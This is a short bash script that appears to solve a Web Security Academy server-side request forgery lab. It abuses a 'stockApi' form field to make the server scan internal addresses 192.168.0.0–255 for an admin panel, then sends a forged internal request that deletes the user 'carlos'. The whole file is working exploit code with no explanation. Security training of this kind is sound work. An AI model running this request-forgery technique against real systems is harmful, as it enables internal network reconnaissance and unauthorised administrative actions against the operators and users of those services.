#!/usr/bin/env bash
set -euo pipefail

scan() {
  local url="$1"
  for ((i = 0; i <= 255; i++)); do
    ip="192.168.0.$i"
    echo -n "scan: $ip --> "
    result=$(
      curl -s -X POST \
           -F "stockApi=http://$ip:8080/admin" \
           "$url" \
      | grep -qF "Could not connect" && echo "Miss" || echo "Find"
    )
    echo "$result"
  done
}

scan_target(){
	  curl -s -X POST \
	       -F "stockApi=http://192.168.0.78:8080/admin/delete?username=carlos" \
	       "https://0a24003603c9c9a18425c23a00f8002c.web-security-academy.net/product/stock" 
}
